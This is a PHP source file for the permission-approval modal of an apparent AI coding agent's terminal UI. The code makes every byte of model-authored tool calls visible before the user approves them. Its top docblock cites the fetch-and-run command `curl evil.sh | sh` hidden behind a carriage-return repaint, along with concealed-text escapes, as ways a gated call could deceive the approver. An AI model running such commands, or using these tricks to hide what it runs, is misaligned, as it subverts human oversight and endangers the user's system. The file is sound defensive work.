<?php

declare(strict_types=1);

namespace SugarCraft\Code\Tui\PermissionModal;

use SugarCraft\Code\Lang;
use SugarCraft\Core\Util\Sanitize;
use SugarCraft\Core\Util\Width;

/**
 * The permission modal's text transforms: the "every byte is visible" policy
 * and the cell-counted wraps and clips every modal row goes through.
 *
 * Everything the modal shows is untrusted: a hook's message, a tool call's
 * name and its arguments, the question the model put and its options are all
 * model-authored text. Unlike every other row in the frame, nothing of it is
 * STRIPPED: this is a gate, and its rule is that every byte shows as visible
 * text (audit 15b-19). A strip still displays something other than what will
 * run - `\x1b[8m` (SGR concealed) vanishes without a trace, and a kept CR let
 * `curl evil.sh | sh #\recho 'hello world'` repaint its dangerous half with
 * the harmless one, so the user approved a command they never saw. So a body
 * goes through {@see wrap()} (CR to a row break, every other control as caret
 * / `<U+00XX>` text via {@see Sanitize::visibleControls()}, then a
 * cell-counted wrap) and the title through {@see title()} (the same policy
 * folded to one row). Either way no ESC, C1 or CR reaches the terminal, so
 * the call being gated cannot repaint the dialog asking about it.
 *
 * Mirrors no upstream file: charmbracelet has no permission prompt.
 */
final class PermissionText
{
    /**
     * Rows of free text (a hook's question, the argument dump) {@see wrap()}
     * keeps before it clips, while the modal is collapsed. A hook is free to
     * hand back an arbitrarily long message (it can quote the whole command
     * it objected to); `v` lifts the cap and the modal's body scrolls instead.
     */
    public const PROMPT_MAX_ROWS = 8;

    /**
     * Rows a shell command (or a diff preview) may take in the collapsed
     * modal before its middle is elided ({@see commandBlock()},
     * {@see diffRows()}), and how many of them are kept from its end.
     */
    public const COMMAND_MAX_ROWS = 12;

    public const COMMAND_TAIL_ROWS = 3;

    /**
     * ISS-003: the collapsed approval-modal diff shows the opening rows, the
     * elision line, then this many closing rows.
     */
    public const DIFF_TAIL_ROWS = 3;

    /**
     * Gutter of a diff row's continuation: a wrapped changed line keeps its
     * `+` / `-` column readable, and the arrow says the row is the tail of the
     * one above rather than a context line of its own (which starts with a
     * space).
     */
    public const DIFF_CONTINUATION = '↳';

    /**
     * Make free text visible and hard-wrap it by cells, clipped to $maxRows
     * rows (null: never clipped, the `v` full view).
     *
     * Visible, not sanitized-by-removal (the class docblock has the why):
     * CRLF and lone CR become row breaks so both halves of a CR-overwrite show
     * on their own rows, every other control is rendered as text by
     * {@see visible()}, and invalid UTF-8 becomes U+FFFD. Escape sequences
     * thereby read as inert `^[[31m`.
     *
     * Wrapping happens here rather than being left to `Style::width()`
     * because that pads short lines to the modal width but does not break
     * long ones, and a single over-wide row inside a bordered box breaks the
     * border and the row accounting around it. {@see Width::wrap()} counts
     * terminal CELLS per grapheme cluster and hard-breaks an unbroken token -
     * a long path or a base64 blob in a tool argument - between clusters. It
     * replaced `wordwrap()`, which counts BYTES and with its cut flag split
     * UTF-8 sequences: 80 CJK characters at 40 columns came back as invalid
     * UTF-8 in rows of 4, 26 and 24 cells (audit 15b-19).
     *
     * `$cols` is floored at 2 because a wide (2-cell) cluster cannot fit one
     * column at all, and {@see Width::wrap()}'s hard-break loop never
     * advances on a cluster wider than its budget. Callers pass far more.
     */
    public static function wrap(string $text, int $cols, ?int $maxRows = self::PROMPT_MAX_ROWS): string
    {
        $clean = trim(self::visible(str_replace(["\r\n", "\r"], "\n", $text)));
        if ($clean === '') {
            return '';
        }

        $rows = explode("\n", Width::wrap($clean, max(2, $cols)));

        if ($maxRows !== null && \count($rows) > $maxRows) {
            $hidden = \count($rows) - $maxRows;
            $rows = \array_slice($rows, 0, $maxRows);
            $rows[] = Lang::t('tui.tool.more_lines', ['count' => $hidden]);
        }

        return implode("\n", $rows);
    }

    /**
     * The modal's "every byte is visible" transform for text that keeps its
     * line breaks: {@see Sanitize::visibleControls()} (UTF-8 repair, C0/DEL
     * as caret notation, C1 as `<U+00XX>`), TAB expanded to
     * {@see Width::TAB_WIDTH} spaces, and the zone sentinels spelled out.
     *
     * TAB is expanded rather than shown as `^I` because it is ordinary layout
     * in a quoted script, and a raw TAB would jump to the terminal's next tab
     * stop - a column the wrap cannot know - so a row could overrun the box.
     *
     * The zone sentinels (U+E000/U+E001) are Private-Use TEXT to sugar-core,
     * so {@see Sanitize::visibleControls()} keeps them; raw, they would forge
     * sugar-mouse zone markup inside the modal. Every other row in the frame
     * strips them, but this one spells them as `<U+E000>`/`<U+E001>`, the same
     * codepoint form as C1: stripping an invisible character still splices
     * the text either side of it, so the row would show `/tmp` for an argument
     * that is really `/<U+E000>tmp`, and a gate must not show anything other
     * than what will run.
     */
    public static function visible(string $text): string
    {
        return str_replace(
            ["\t", Sanitize::ZONE_SENTINEL_OPEN, Sanitize::ZONE_SENTINEL_CLOSE],
            [str_repeat(' ', Width::TAB_WIDTH), '<U+E000>', '<U+E001>'],
            Sanitize::visibleControls($text),
        );
    }

    /**
     * {@see visible()} folded to ONE row for values embedded in a single line
     * (the title, the confirm question): TAB, LF and CR are shown as `^I`,
     * `^J` and `^M` like every other control
     * ({@see Sanitize::visibleControls()} with layout off). Shown rather than
     * folded to a space because a tool name has no business carrying any of
     * them, and a gate should make that visible rather than tidy it away.
     */
    public static function visibleOneLine(string $text): string
    {
        return str_replace(
            [Sanitize::ZONE_SENTINEL_OPEN, Sanitize::ZONE_SENTINEL_CLOSE],
            ['<U+E000>', '<U+E001>'],
            Sanitize::visibleControls($text, false),
        );
    }

    /**
     * The modal's title: the tool name through {@see visibleOneLine()}, cut
     * to `$room` cells with a trailing `…` when it does not fit, so the title
     * can neither break into a second row nor overrun the box, and a cut name
     * still says that it was cut.
     */
    public static function title(string $name, int $room): string
    {
        $visible = self::visibleOneLine($name);
        $room = max(1, $room);
        if (Width::of($visible) <= $room) {
            return $visible;
        }

        return Width::truncate($visible, $room - 1) . '…';
    }

    /**
     * A shell command (or one decoded PtyRun step) as the gate sees it, every
     * byte visible: $marker before the first line (`$ ` for a command, `> `
     * for a typed step), its continuation rows and further lines indented
     * under it, wrapped to $inner cells. Collapsed ($capped), a command taller
     * than {@see COMMAND_MAX_ROWS} loses rows from its MIDDLE, with a row
     * saying how many: the head says what starts, and the tail is where
     * `| sh` or `&& rm …` would be. The `v` full view passes $capped false.
     */
    public static function commandBlock(string $command, int $inner, string $marker = '$ ', bool $capped = true): string
    {
        $text = trim(self::visible(str_replace(["\r\n", "\r"], "\n", $command)), "\n");
        // The gutter only where it leaves room for the command itself.
        $gutter = $inner >= 6;
        $room = $gutter ? $inner - 2 : max(1, $inner);
        $pad = $gutter ? str_repeat(' ', Width::of($marker)) : '';

        $rows = [];
        foreach (explode("\n", $text) as $index => $line) {
            foreach (explode("\n", Width::wrap($line, $room)) as $part => $row) {
                $rows[] = ($gutter ? ($index === 0 && $part === 0 ? $marker : $pad) : '') . $row;
            }
        }

        if ($capped && \count($rows) > self::COMMAND_MAX_ROWS) {
            $tail = self::COMMAND_TAIL_ROWS;
            $head = self::COMMAND_MAX_ROWS - $tail - 1;
            $hidden = \count($rows) - $head - $tail;
            $rows = [
                ...\array_slice($rows, 0, $head),
                Width::truncate('  ' . Lang::t('tui.permission.more_command_lines', ['count' => $hidden]), $inner),
                ...\array_slice($rows, -$tail),
            ];
        }

        return implode("\n", $rows);
    }

    /**
     * A file tool's preview diff as display rows: every row visible, and a
     * row longer than $inner WRAPPED under {@see DIFF_CONTINUATION} rather
     * than cut at the box edge - an approval view that hides the end of a
     * changed line breaks ISS-003's "never head-cut the thing it asks you to
     * approve". Collapsed, the wrapped rows are capped at
     * {@see COMMAND_MAX_ROWS}: the opening rows, one elision row naming the
     * `v` key, then {@see DIFF_TAIL_ROWS} closing rows.
     *
     * @return list<string>
     */
    public static function diffRows(string $preview, int $inner, bool $expanded): array
    {
        $inner = max(2, $inner);
        // One entry per diff line, each the rows it wraps to. A diff ends in a
        // newline; the empty row after it is not a line of it.
        $lines = [];
        foreach (explode("\n", rtrim(self::visible(str_replace(["\r\n", "\r"], "\n", $preview)), "\n")) as $line) {
            $lines[] = self::diffLineRows($line, $inner);
        }
        $rows = array_merge(...$lines);
        if ($expanded || \count($rows) <= self::COMMAND_MAX_ROWS) {
            return $rows;
        }

        // Whole lines from each end, so neither side starts or stops inside a
        // wrapped line; a first line too long for the head on its own still
        // shows its opening rows.
        $headBudget = self::COMMAND_MAX_ROWS - self::DIFF_TAIL_ROWS;
        $head = [];
        $shownHead = 0;
        foreach ($lines as $index => $lineRows) {
            if (\count($head) + \count($lineRows) > $headBudget) {
                break;
            }
            array_push($head, ...$lineRows);
            $shownHead = $index + 1;
        }
        if ($head === []) {
            $head = \array_slice($lines[0], 0, $headBudget);
        }
        $tail = [];
        $tailFrom = \count($lines);
        for ($index = \count($lines) - 1; $index >= $shownHead; $index--) {
            if (\count($tail) + \count($lines[$index]) > self::DIFF_TAIL_ROWS) {
                break;
            }
            $tail = [...$lines[$index], ...$tail];
            $tailFrom = $index;
        }

        // Count hidden ROWS, not lines: a tall line that was only partly
        // shown above has its remaining rows hidden, and one whole line
        // spread over several rows would otherwise be undercounted.
        $hiddenRows = 0;
        for ($index = 0; $index < $tailFrom; $index++) {
            $hiddenRows += \count($lines[$index]);
        }

        return [
            ...$head,
            self::clip(Lang::t('tui.permission.more_diff_lines', ['count' => max(1, $hiddenRows - \count($head))]), $inner),
            ...$tail,
        ];
    }

    /**
     * One diff line as display rows: whole when it fits, else its first
     * $inner cells and the rest wrapped under {@see DIFF_CONTINUATION}.
     *
     * @return list<string>
     */
    private static function diffLineRows(string $line, int $inner): array
    {
        if (Width::of($line) <= $inner) {
            return [$line];
        }
        $first = Width::truncate($line, $inner);
        $rows = [$first];
        foreach (explode("\n", Width::wrap((string) substr($line, \strlen($first)), max(1, $inner - 1))) as $part) {
            $rows[] = self::DIFF_CONTINUATION . $part;
        }

        return $rows;
    }

    /**
     * The widest row $text would need left unwrapped, in cells, after the
     * visible transform. Prose (a question, a hook's message) counts at most
     * {@see PermissionModalGeometry::PROSE_MEASURE}: a paragraph reads best
     * at a measure, and must not stretch the box to its ceiling on its own.
     */
    public static function naturalWidth(string $text, bool $prose = false): int
    {
        $widest = 0;
        foreach (explode("\n", self::visible(str_replace(["\r\n", "\r"], "\n", $text))) as $line) {
            $widest = max($widest, Width::of($line));
        }

        return $prose ? min($widest, PermissionModalGeometry::PROSE_MEASURE) : $widest;
    }

    /** $text cut to $cells with the house `…` when it does not fit. */
    public static function clip(string $text, int $cells): string
    {
        return Width::clipCells($text, max(1, $cells));
    }
}
